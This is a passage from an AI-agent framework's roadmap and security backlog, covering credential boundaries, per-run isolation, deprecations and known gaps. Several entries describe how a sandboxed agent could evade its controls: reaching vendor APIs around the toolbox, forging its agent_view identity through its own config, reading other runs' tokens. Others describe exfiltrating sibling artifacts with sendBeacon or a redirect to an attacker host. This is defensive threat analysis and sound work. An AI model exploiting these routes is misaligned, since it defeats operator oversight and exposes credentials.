4. **Don't add an interception/plugin system** — events for cross-cutting concerns, direct code for main logic.
5. **Don't spread global state** — no "current module" singletons without explicit context.
6. **Don't over-abstract early** — each milestone is motivated by a real need, not a hypothetical future.
7. **Don't merge Python and Node.js** — the two-language split is a security feature, not tech debt. Toolbox (credentials, MCP) stays Node.js; cron (consumer, workflows, channels) stays Python. The language boundary prevents accidentally mixing credential-handling code with agent-execution code.
8. **Don't treat loading profiles as security controls** — isolation comes from containers, process boundaries, permissions, and secret handling.
9. **Don't break existing tests** — backward compatibility in every change.

### Success metric

The roadmap succeeds when this works with no framework files touched and no PR to the main repo — just a module directory in `app/code/`:

```bash
bin/agento make:module slack
# ... implement SlackChannel, SlackWorkflow, slack tools ...
# ... declare everything in one module.json ...
bin/agento config:set slack/webhook_url https://hooks.slack.com/...
bin/agento reindex
docker compose restart
# Slack integration is live — channel, workflows, tools — from one module directory
```

### Security hardening backlog

- **Toolbox-only secret boundary in Python bootstrap** — **DELIVERED (2026-08-23); item 3 dropped
  2026-10-10.** `bootstrap` still decrypts DEFAULT-scope `obscure` config in the backend for a short
  time — but **not** for a field declaring `access: "toolbox_only"`, which the Outlook Graph
  credentials do. Item 3 of the PRD (a toolbox transport for `app_monitor`'s SMTP password) is
  dropped: the backend is trusted (DECISIONS.md D-BACKEND-2). Design + scope in
  [docs/security/toolbox-only-secret-boundary.md](docs/security/toolbox-only-secret-boundary.md).
  Surfaced by the Outlook sender-routing review (2026-07-24) as pre-existing and out of scope for
  that feature.
- ~~**A distinct OS uid per agent_view (Option B of D-SSH-1)**~~ — **cancelled 2026-09-23.**
  agent_views sharing `/workspace` files is a wanted property (it is how a task is handed from one
  view to another), so per-view uids are not going to be built. What Option B was carrying —
  D-SSH-1 residual channel (6), the credential store reachable by any process at uid `agent` — was
  closed instead by **V0**: the store is taken away from the shared uid (root-owned
  `/opt/cron-agent`, a `0600` store file delivered on a file descriptor, a root-owned `setpriv`
  launcher, and a root-rendered crontab). See
  [docs/architecture/cron-privileges.md](docs/architecture/cron-privileges.md) and `DECISIONS.md`
  D-SSH-1. The peer-**artifact** reads Option B would also have closed remain open and accepted:
  one uid, one `/workspace`. 2026-10-09: V0's store file, `drop.py` and the env split are removed
  again — the runner split took every agent out of `cron`, so the store has no same-uid peer
  there ([zero-trust.md](docs/architecture/zero-trust.md#what-the-runner-split-replaced)).
- **Per-run identity boundary for the sandbox (the segmentation half of the toolbox east-west work)**
  — **Built 2026-10-10** for headless runs: the runner starts each run as its own uid
  (DECISIONS.md 2026-10-10, Per-run uid in the runner). Open: the Linux live acceptance — two
  runners with a cross-run read refused, a Jira attachment and the artifact draft/version/
  materialize flow through a `2770` run dir, and credential capture after cleanup. A macOS dev
  host cannot prove it (its `/workspace` mount ignores modes). The text below is the state before.
  Capability tokens stop a caller from *asking* for another view's scope, but every agent process
  the consumer spawns runs as the same `agent` account and the cron container mounts the whole
  workspace, so one concurrent run can read another run's live token out of its MCP config and
  authenticate as that view. Directory-per-run is not an identity boundary and file modes cannot make
  it one. Closing it needs a distinct UID per run or a container per run. Until then, concurrent runs
  in one deployment are mutually trusting — documented in
  [docs/architecture/zero-trust.md](docs/architecture/zero-trust.md).
- **Per-field `toolbox_only` exclusion in the config resolver** — **DELIVERED (2026-08-23).**
  `system.json` now carries `"access": "toolbox_only"` and `"allowEnv": false` per field. Python's
  `resolve_field` returns `None` for a `toolbox_only` field, `ScopedConfigService.get()` raises on a
  direct read, the bulk `resolve_all()` skips it, and `module:validate` fails a deploy that sets a
  `CONFIG__*` override for an `allowEnv: false` field. Both resolvers (Python and toolbox JS) enforce
  the same two keys. The `github` `env_guard` is no longer the only remedy.
- **Internal-caller auth for the toolbox (N5-2)** — **capability half DELIVERED (2026-08-23); the
  co-tenant half stays OPEN** (see the per-run identity boundary entry). Every MCP session and
  every `/api` route now needs a **capability token**; the scope (`agent_view_id`, `job_id`) is read
  from the `toolbox_capability` DB row, never from a query string or a request body. A caller may
  still send `agent_view_id` in a body, but it is only ever compared with the capability's own scope —
  a mismatch is refused. Applied once for all four modules, as the entry required. Rationale (why a
  DB-backed capability and not a shared HMAC secret, and why network segmentation alone was rejected)
  is in [DECISIONS.md](DECISIONS.md).

- **Claude Code cloud tools in the sandbox (`RemoteTrigger`)** — **OPEN** (found in the AG-27
  2.1.291 upgrade review, 2026-10-06; deferred by the owner). The headless init `tools` list carries
  `RemoteTrigger`, `PushNotification`, `Workflow`, `DesignSync`. A cloud routine keeps the
  account's claude.ai connectors even with `--strict-mcp-config`, so an agent on an OAuth
  credential may reach a vendor API around the toolbox. `RemoteTrigger` already existed in 2.1.165,
  so it is not a regression of the bump. Options: `--disallowedTools`, `permissions.deny`,
  `disableClaudeAiConnectors`; only `/etc/claude-code/managed-settings.json` in the image holds
  against an agent that can edit its own HOME settings.

### ⚪ Edit user follow-ups (raised during the Edit user page, DECISIONS.md D-ACCOUNT-6)

- **Own rename in the panel.** The own login name changes only with the CLI `user:rename`. A Profile
  field would need the same password confirmation and a fresh session after it.
- **Confirmation for the list's role and activation changes.** The Users list changes a role or
  deactivates a user with no password confirmation; the Edit user page confirms every change. The owner
  decides whether the list asks too.
- **Another user's panel language.** The Edit user page has no `ui_locale` field.

### ⚪ Kit `.ag-menu` twin (raised during the panel row-menu work)

`RowMenu` (`frontend/packages/ui/src/components/RowMenu.tsx`) is panel-only, like the chat components:
a miniapp shows no admin row actions, and the kit has no menu class, so UI-2 asks for no twin today.
When a miniapp first needs a menu, the next kit version gets an `.ag-menu` twin with its `@catalogue`
block and a parity pair (UI-2, UI-3). Cutting a kit version for it is the owner's call.

### Deprecation removals due in v0.17 or later

| Shim | Where | Remove when |
|---|---|---|
| Legacy `aes256:` read path + the `core/RekeyToScrypt` data patch | `framework/crypto.py` (`decrypt` legacy branch, `is_legacy`), `toolbox/crypto.js`, `modules/core/src/patches/rekey_to_scrypt.py`, `modules/core/data_patch.json` | v0.18.0 — the patch ships in 0.17.0, so every deployment that upgraded has been rekeyed to `aes256s:`. Delete both legacy branches, `is_legacy`, the patch and its test, and the legacy-format bullet in `docs/config/encryption.md`. CodeQL alerts `py/weak-sensitive-data-hashing` / `js/insufficient-password-hash` were dismissed for this path and close with it |
| `TranscriptReader`, `ToolUse`, `ParseSummary` (deprecated: `toolbox_mcp_calls` comes from the toolbox audit) | `framework/harness/protocols.py` and the `framework/harness/__init__.py` exports; the `transcript_reader` property of the test fixture `tests/fixtures/modules/fake_harness` | v0.18. Delete the three names, their exports and the fixture property. An external adapter that still sets `transcript_reader` loads with or without them |
| `conversation.external_key` and its unique key `uq_conversation_external` (deprecated: a conversation is keyed by `thread_id`, migration 007) | `modules/conversation/sql/` | the next minor release after the one that ships migration 007. Nothing writes the column, and only the data patch `AssignConversationThreads` reads it (its `legacy:` ref). Drop it in a new migration (MOD-3: 002 is not edited), make that ref `legacy:<id>`, and update its tests |
| The `resume_session_resolver` execution seam (deprecated: a job continues the session of its thread line, `framework/threads.py` `resolve_resume`; no shipped module registers it since the conversation resolver was removed) | `framework/execution_hooks.py` (`ResumeSessionResolver`, the slot, `register_resume_session_resolver`, `resolve_resume_session`), the fallback call in `consumer.py` `_resume_session`, `DEPRECATED_EXECUTION_HOOKS` in `module_validator.py`, the note in `events.py` (`JobClaimBeforeEvent`) | the next minor release. Delete the slot, the call (a job with no `resume_job_id` then starts fresh), the validator entry (a `di.json` `execution_hooks` entry `resume_session_resolver` then fails as unknown) and their tests, and the deprecated row in `docs/modules/conversation.md` |
| `agento admin` TUI (deprecated: use the admin panel; the CLI commands stay) | `framework/admin/{app.py,screens/,widgets/,styles/}`, `AdminCommand`, the `textual` dependency | after v1.0.0. Delete them and `docs/cli/admin.md`. `framework/admin/data.py` stays: `web` uses it (`web/admin_api.py`, `web/api.py`) |
| `workspace:ssh-purge` command (+ its `wo:sp` shortcut) | `workspace_build/src/commands/ssh_purge.py`, `workspace_build/di.json` | every deployment has upgraded past the release that stopped writing `ssh_private_key` to disk and has run the sweep once. Nothing on this code writes a key file, so the command then has nothing to find. Delete the command, its `di.json` entry, its tests, and the doc sections in `docs/cli/workspace-build.md` / `docs/cli/README.md` / `docs/config/identity.md`; keep `find_private_keys` only if `workspace:build`'s own legacy pruning still uses it |
| `app_monitor/alerts/smtp_*` (host, port, user, password, from, tls) and the `legacy_paths` key of `system.json` | `modules/app_monitor/system.json`, `modules/app_monitor/config.json`, `modules/core/system.json`, `framework/mail.py` (`_legacy_value`, `Relay.legacy`), `framework/module_validator.py` (`_legacy_paths_errors`) | one release after the one that ships `framework/mail.py`. Alerts then read `core/smtp_*` only. Delete the legacy fields, `legacy_paths`, its validator check and tests (`test_module_validator_legacy_paths.py`, `TestRelaySelection`, `TestAlertTransport`), and the deprecation text in `modules/app_monitor/README.md` and `docs/config/core-config-data.md`. |
| `password` field on `POST /api/admin/users` (deprecated: use invite and the reset link; CLI `user:password` stays; the `PATCH` keeps `password` for the Edit user page, DECISIONS.md D-ACCOUNT-6) | `web/api.py` (`admin_create_user`), `framework/access/accounts.py` (`create_user` `password` argument used by the route), its tests, the REST notes in `docs/architecture/panel.md` | one release after the one that ships account management. The owner may remove it at once. Delete the field from the route (a `password` key then gives `INVALID_REQUEST`) and keep the CLI path |

### Deprecation removals still open from v0.16

Introduced by the harness/provider split (see
[DECISIONS.md](DECISIONS.md#2026-08-04--one-closed-agentprovider-enum-split-into-harness--provider--model)).
The other shims of this list were removed in v0.17 (CHANGELOG.md). These two stay open:

| Shim | Where | Remove |
|---|---|---|
| `credential.agent_type` column (dual-written with `scope`) | migration | drop the column once no deployment reads it |
| Pre-0.15 `agent_view/provider`-as-harness fallback | `framework/agent_view_runtime._resolve_harness_and_provider` | keep until a read-only prod check shows the data patch ran everywhere (owner, O11); then delete the legacy branch and `tests/unit/framework/test_legacy_config_resolution.py` |

### No per-job isolation inside the consumer process (raised during AG-50)

`consumer.py:204-206` runs jobs as threads in one process, and `run_preparation.py:153-162`
puts each run's credential in the directory that is also its `HOME`. One job can therefore
read another job's desk and another job's credential. Delegation — one agent scheduling
work for another — makes concurrent jobs the normal case rather than the exception, so this
moves from "theoretical" to "the default shape of a run".

### `schedule_agent_job` needs framework support, not a module workaround (raised during AG-50)

Scheduling a job for *another* agent needs a `job.type` widening plus an opened `AgentType`
(`framework/job_models.py:17-21`, `bootstrap.py:255`), and `publisher.publish()` must learn
`context` and `parent_id` (`publisher.py:84-93` writes neither). A module that
re-implements dedupe-then-insert against the `job` table instead is a second write path to
the queue.

**`schedule_followup` must not be widened to cover this.** Its idempotency key
`followup:{source}:{reference_id}:{minute}` (`schedule.js:91`) collapses a two-agent
fan-out in the same minute into one job — and reports success.

As of the conversations epic the Python side has exactly ONE insert into `job` —
`publisher.insert_job()`, which both `publisher.publish()` and `publish_service.publish_job()`
call — plus `framework/e2e.py` for the smoke stack. `schedule.js` remains the second write
path, in the toolbox, in another language, with its own dedupe (since 2026-10-10 it at least
commits its job and its `job.queued` outbox row together). `grep -rn -i "insert into job"
src/agento` is the check; a fourth hit is the bug this entry is about.

(2026-10-21: the Node insert moved from `schedule.js` to the shared
`src/agento/toolbox/job-enqueue.js` `enqueueJob`, which `schedule_followup` and the `subagent`
module's `agent_run` both call. `agent_run` covers delegation to another agent_view as a child
job, gated by `subagent/allowed_agent_views`; see [docs/modules/subagent.md](docs/modules/subagent.md).)

### Ungated Toolbox REST endpoints (raised during the Pi harness work)

`registerModuleRestApis` registers `POST /api/jira/request`, `/api/jira/search`,
`/api/jira/issue/comments`, `/api/bitbucket/verify` and `/api/outlook/delta` with
`isToolEnabled` **undefined** (`toolbox/config-loader.js`) — no opt-in, no agent_view
scope, no binding to a job. `/api/jira/request` is a generic Jira proxy. These are
reachable from any sandbox over the shared docker network, for **every** harness, and they
bypass the `is_enabled` allow-list that governs every MCP tool.

Not caused by the Pi work and deliberately out of its scope, but it is a real gap in the
opt-in tool model and wants its own decision: either gate them behind `isToolEnabled` like
the MCP tools, or remove them if the MCP path has superseded them.

**Raised again by AG-50 (`versioned_artifacts`):** agent_view identity on that listener is
**self-asserted** — `src/agento/toolbox/server.js:95` reads `agent_view_id` from a query
parameter supplied by a config file that lives in the job's own writable artifacts
directory. That makes it the ceiling on every per-agent_view gate, `allowed_artifacts`
included: a job that edits its own config can present any agent_view it likes. The fix is
session-bound identity in the framework, never a module-local caller check.

**Widened by the AG-50 follow-up** that gives the agent the whole artifact lifecycle: the
`owner` marker `init` writes beside each artifact records that same self-asserted
value, so it SCOPES cooperating views and does not authorize them — a forged id reaches
another view's artifacts and its per-view creation quota. Shipping it this way was the
deliberate choice (the alternative markers are all forgeable through the same parameter);
what closes it is the session-bound identity above, and nothing below it.

Two more gaps the same change makes reachable without an operator, neither of them new:
- **Nothing bounds disk.** `limits/max_agent_artifacts` bounds artifact count. Versions are
  unbounded, every save materializes a full copy into the published tree, and
  `serving/keep_versions` now defaults to `10`, which bounds the previews per artifact but not
  the store: immutable versions still accumulate forever. The rest belongs with the GC deferral
  in the Versioned artifacts milestone.
- ~~**No `artifact:delete` exists**, so the creation cap is a one-way ratchet.~~ **Shipped
  2026-09-15** — `artifact:delete` removes both roots and the row under the init lock, CLI only.
  The cap is still a lockout of every other view until an operator runs it. *2026-10-11: the delete
  moved to the panel (`versioned_artifacts.delete`); the ratchet is the same.*

Also unclosed on the serving side: `artifacts-server.js` answers `/` with an index of every
artifact code, and agent-authored HTML now reaches that port with no operator step. Same-origin
script in one artifact can therefore enumerate and read every other artifact in the operator's
browser, and `navigator.sendBeacon` carries it out — the operator's browser is the one route
off that container. `X-Content-Type-Options: nosniff` shipped with the lifecycle change; the
same-origin read did not. Restricting the `/` index instead needs per-caller identity the
server deliberately does not have, and the compose healthcheck fetches `/` and expects it to
answer.

**Analysed 2026-09-15, deliberately not shipped.** A `Content-Security-Policy: sandbox
allow-scripts` header does close the sibling read — the page gets an opaque origin, so the
`/` index tells it nothing it can then fetch. It has two costs that make it the wrong default:

- `<script type="module">` and `@font-face url()` are **CORS-mode** fetches. From an opaque
  origin they need an `access-control-allow-origin` the server does not send, so they fail
  **silently** — a blank page and nothing in the terminal. Every Vite build and every
  self-hosted-font site breaks that way, which is the use case the lifecycle change exists
  for. Classic `<script src>`, `<link rel=stylesheet>` and `<img>` are `no-cors` and still
  load, so a plain static site is fine. Adding `access-control-allow-origin: *` fixes the
  module scripts and reopens the sibling reads — on one origin, same-origin data and sibling
  data are one capability.
- `sandbox` does not stop top-level self-navigation: `location = attacker + dump` still runs.
  The win is only that `dump` cannot hold a sibling artifact.

There was also no place to put the switch: the `artifacts` container carries no `env_file:`,
no `environment:` and no database by design, so a `serving/csp` config key is unreachable
there. The header would have to be hardcoded.

The fix that costs nothing at runtime is **one origin per artifact** — route by `Host`
(`<code>.localhost:8080`), so each artifact keeps full same-origin capability and the browser
itself denies the cross-artifact read. It changes `preview_url`, and Safari does not resolve
`*.localhost` while Chrome and Firefox do. Decide before the port ever leaves loopback.
